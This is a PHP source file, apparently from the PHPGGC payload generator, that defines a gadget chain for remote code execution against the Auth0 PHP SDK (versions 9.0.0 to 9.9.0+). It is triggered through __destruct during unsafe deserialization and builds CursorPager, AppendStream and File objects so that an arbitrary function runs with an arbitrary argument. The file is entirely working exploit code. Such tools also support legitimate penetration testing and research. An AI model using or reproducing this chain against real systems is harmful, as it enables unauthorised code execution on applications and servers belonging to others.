<?php

namespace GadgetChain\Auth0;

class RCE1 extends \PHPGGC\GadgetChain\RCE\FunctionCall
{
    public static $version = '9.0.0 <= 9.9.0+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'Needs AppendStream of guzzlehttp/psr7 2.x, installed with Guzzle 7. Fails with guzzlehttp/psr7 3.x (Guzzle 8). The function is called once and no exception is thrown.';

    public function generate(array $parameters)
    {
        $pager = new \Auth0\SDK\API\Management\Core\Pagination\CursorPager($parameters['function'], $parameters['parameter']);
        $stream = new \GuzzleHttp\Psr7\AppendStream($pager);

        return new \Auth0\SDK\API\Management\Utils\File($stream);
    }
}
